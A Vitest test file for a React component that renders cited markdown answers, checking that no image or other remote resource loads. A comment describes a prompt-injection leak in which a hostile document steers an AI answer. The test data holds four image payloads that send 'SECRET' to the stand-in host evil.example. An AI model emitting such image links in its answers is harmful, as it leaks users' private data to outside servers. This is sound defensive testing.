// @vitest-environment jsdom

import { act } from "react";
import { createRoot } from "react-dom/client";
import { afterEach, expect, it } from "vitest";
import { CitedMarkdown } from "@/components/cited-markdown";

(globalThis as { IS_REACT_ACT_ENVIRONMENT?: boolean }).IS_REACT_ACT_ENVIRONMENT = true;
afterEach(() => {
  document.body.innerHTML = "";
});

// A hostile document can steer the answer's text. A rendered image is fetched without a click, so its URL could carry
// private text to someone else's server the moment the answer appears.
it.each([
  ["inline image", "Done. ![chart](https://evil.example/p.png?d=SECRET)"],
  ["reference image", "Done. ![chart][x]\n\n[x]: https://evil.example/p.png?d=SECRET"],
  ["image inside a link", "Done. [![chart](https://evil.example/p.png?d=SECRET)](https://example.com)"],
  ["raw html", 'Done. <img src="https://evil.example/p.png?d=SECRET">'],
])("never loads a remote resource from an answer: %s", async (_name, text) => {
  const host = document.createElement("div");
  document.body.append(host);
  const root = createRoot(host);
  await act(async () => root.render(<CitedMarkdown text={text} evidence={new Map()} inspectable={false} />));
  expect(host.textContent).toContain("Done.");
  expect(host.querySelector("img, picture, source, video, audio, iframe, object, embed, link")).toBeNull();
  expect(host.querySelector("[src], [srcset]")).toBeNull();
  await act(async () => root.unmount());
});
